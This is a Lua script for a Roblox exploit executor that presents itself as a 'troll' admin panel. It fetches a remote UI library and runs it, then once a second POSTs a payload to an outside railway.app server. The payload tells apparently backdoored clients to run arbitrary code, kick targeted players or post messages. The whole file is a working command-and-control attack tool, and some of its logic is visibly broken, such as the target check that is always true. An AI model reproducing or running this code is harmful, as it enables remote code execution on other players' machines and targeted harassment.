local UseTarget = true
active = true
getgenv().RunCodeOn = false
getgenv().RunCodeCode = [[ print("dumbass no code") ]]
getgenv().SendMessage = false
getgenv().SendMessageMessage = "You have been clapped"
getgenv().KickMessage = "clapped"
getgenv().KickPlayer = false
local Library = loadstring(game:HttpGet("https://raw.githubusercontent.com/RuinWare/RuinUI/refs/heads/main/Library.lua"))()

local window = Library:CreateWindow({
    name = "ruinware admin panel bullshit",
    subtitle = "panel | v1.0",
})

local tab = window:CreateTab({ name = "stuff", })

tab:CreateLeftRow()
tab:CreateSection({ name = "trolls",})

tab:CreateInput({
    name = "target",
    value = "Everyone",
    callback = function(text)
        getgenv().target = text
        if text == "Everyone" or "everyone" then
            UseTarget = false
        end
    end,
})

tab:CreateButton({
    name = "Run custom code",
    callback = function()
        getgenv().RunCodeOn = true
        task.wait(3)
        getgenv().RunCodeOn = false
    end,
})
tab:CreateInput({
    name = "code:",
    value = "",
    callback = function(text)
        getgenv().RunCodeCode = loadstring(text)()
    end,
})

tab:CreateButton({
    name = "send message",
    callback = function()
        getgenv().SendMessage = true
        task.wait(3)
        getgenv().SendMessage = false
    end,
})

tab:CreateInput({
    name = "message:",
    value = "You have been clapped",
    callback = function(text)
        getgenv().SendMessageMessage = text
    end,
})

tab:CreateRightRow()
tab:CreateSection({ name = "Useful", })

tab:CreateButton({
    name = "kick user",
    callback = function()
        getgenv().KickPlayer = true
        task.wait(3)
        getgenv().KickPlayer = false
    end,
})
tab:CreateInput({
    name = "message:",
    value = "clapped",
    callback = function(text)
        getgenv().KickMessage = text
    end,
})

-- thing
local RunService = game:GetService("RunService")

local function serialize(v)
    local t = type(v)
    if t == "string" then return string.format("%q", v)
    elseif t == "number" or t == "boolean" then return tostring(v)
    elseif t == "nil" then return "nil"
    elseif t == "table" then
        local parts = {}
        for k, val in pairs(v) do
            parts[#parts + 1] = "[" .. serialize(k) .. "]=" .. serialize(val)
        end
        return "{" .. table.concat(parts, ",") .. "}"
    else
        return string.format("%q", tostring(v))
    end
end

local assigns = string.format([=[
    getgenv().RUNCCODE = %s
    getgenv().CCODE = %s
    getgenv().KICKTHEPLAYER = %s
    getgenv().TROLLMESSAGE = %s
    getgenv().MESSAGETEXTMESSAGESEND = %s
    getgenv().SENDMESSAGES = %s
]=],
    serialize(getgenv().RunCodeOn),
    serialize(getgenv().RunCodeCode),
    serialize(getgenv().KickPlayer),
    serialize(getgenv().KickMessage),
    serialize(getgenv().SendMessageMessage),
    serialize(getgenv().SendMessage)
)

-- Build the inner code that runs every heartbeat
local inner
if UseTarget == true then
    inner = string.format([=[
    if game.Players.LocalPlayer.Name == %s then
%s
    end
]=], serialize(getgenv().target), assigns)
else
    inner = assigns
end

-- Wrap it in a Heartbeat connection
local payload = string.format([=[
local RunService = game:GetService("RunService")
if getgenv()._hbConn then getgenv()._hbConn:Disconnect() end
getgenv()._hbConn = RunService.Heartbeat:Connect(function()
%s
end)
]=], inner)

-- Send every second
while true do
    pcall(function()
        http_request({
            Url = "https://dddddskwkswmwmsks.up.railway.app/",
            Method = "POST",
            Headers = { ["Content-Type"] = "text/plain" },
            Body = payload,
        })
    end)
    task.wait(1)
end
